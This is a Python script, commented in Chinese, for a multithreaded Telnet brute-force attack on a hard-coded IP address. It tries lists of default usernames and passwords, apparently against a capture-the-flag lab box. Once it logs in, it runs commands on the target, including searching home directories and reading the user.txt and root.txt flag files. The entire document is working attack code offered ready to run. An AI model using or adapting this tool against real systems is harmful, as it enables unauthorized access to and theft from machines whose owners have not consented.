#!/usr/bin/env python
# -*- coding: utf-8 -*-
"""
超快速Telnet暴力破解 - 优化版
"""

import socket
import time
import threading
from queue import Queue
import sys

# 全局变量
found = None
stop = False
lock = threading.Lock()
tested = 0
total = 0

def try_login(host, port, user, pwd):
    """快速登录测试"""
    global found, stop
    
    if stop:
        return False
    
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(3)
        s.connect((host, port))
        
        time.sleep(0.2)
        s.recv(2048)
        
        s.send((user + "\n").encode())
        time.sleep(0.2)
        s.recv(2048)
        
        s.send((pwd + "\n").encode())
        time.sleep(0.8)
        
        resp = s.recv(2048).decode('utf-8', errors='ignore')
        
        if "incorrect" not in resp.lower() and "failed" not in resp.lower():
            s.send(b"id\n")
            time.sleep(0.3)
            verify = s.recv(2048).decode('utf-8', errors='ignore')
            
            if "uid=" in verify:
                with lock:
                    if not found:
                        found = (user, pwd, s)
                        stop = True
                return True
        
        s.close()
        return False
    except:
        return False

def worker(host, port, q):
    """工作线程"""
    global tested, stop
    
    while not stop:
        try:
            user, pwd = q.get(timeout=0.5)
            
            if stop:
                q.task_done()
                break
            
            success = try_login(host, port, user, pwd)
            
            with lock:
                tested += 1
                if tested % 50 == 0:
                    print(f"\r[*] Tested: {tested}/{total}", end="", flush=True)
                
                if success:
                    print(f"\n\n[+] SUCCESS! {user}:{pwd if pwd else '(empty)'}")
            
            q.task_done()
        except:
            break

def main():
    global total
    
    host = "10.129.98.72"
    port = 23
    threads = 50  # 50线程
    
    print("=== Ultra Fast Telnet Brute Force ===")
    print("=" * 60)
    print(f"Target: {host}:{port}")
    print(f"Threads: {threads}")
    print()
    
    # 用户名
    users = ["root", "admin", "user", "guest", "test", "megatron", 
             "optimus", "bumblebee", "administrator", "support"]
    
    # 密码（包含空密码）
    pwds = [
        "",  # 空密码
        "root", "toor", "admin", "password", "123456", "12345", "1234",
        "pass", "test", "guest", "changeme", "default", "letmein",
        "qwerty", "abc123", "111111", "000000", "654321", "password1",
        "admin123", "root123", "test123", "megatron", "optimus",
        "P@ssw0rd", "Password1", "Welcome1", "qwerty123"
    ]
    
    # 添加更多密码
    for i in range(10):
        pwds.append(str(i) * 4)
    
    for year in range(2020, 2025):
        pwds.append(str(year))
    
    total = len(users) * len(pwds)
    
    print(f"Usernames: {len(users)}")
    print(f"Passwords: {len(pwds)}")
    print(f"Total: {total}")
    print()
    print("Starting attack...")
    print()
    
    # 创建队列
    q = Queue()
    for u in users:
        for p in pwds:
            q.put((u, p))
    
    # 启动线程
    ts = []
    for _ in range(threads):
        t = threading.Thread(target=worker, args=(host, port, q))
        t.daemon = True
        t.start()
        ts.append(t)
    
    # 等待
    try:
        q.join()
    except KeyboardInterrupt:
        print("\n\nInterrupted")
        global stop
        stop = True
    
    for t in ts:
        t.join(timeout=0.5)
    
    print()
    print()
    print("=" * 60)
    
    if found:
        user, pwd, sock = found
        print(f"[+] SUCCESS!")
        print(f"Credentials: {user}:{pwd if pwd else '(empty)'}")
        print()
        
        # 执行命令
        cmds = ["whoami", "id", "find / -name '*.txt' -path '/home/*' 2>/dev/null",
                "cat /home/*/user.txt 2>/dev/null", "cat /root/root.txt 2>/dev/null"]
        
        for cmd in cmds:
            print(f"$ {cmd}")
            sock.send((cmd + "\n").encode())
            time.sleep(1)
            try:
                print(sock.recv(4096).decode('utf-8', errors='ignore'))
            except:
                pass
            print()
        
        sock.close()
    else:
        print(f"[-] FAILED (tested {tested} combinations)")

if __name__ == "__main__":
    try:
        main()
    except Exception as e:
        print(f"\nError: {e}")
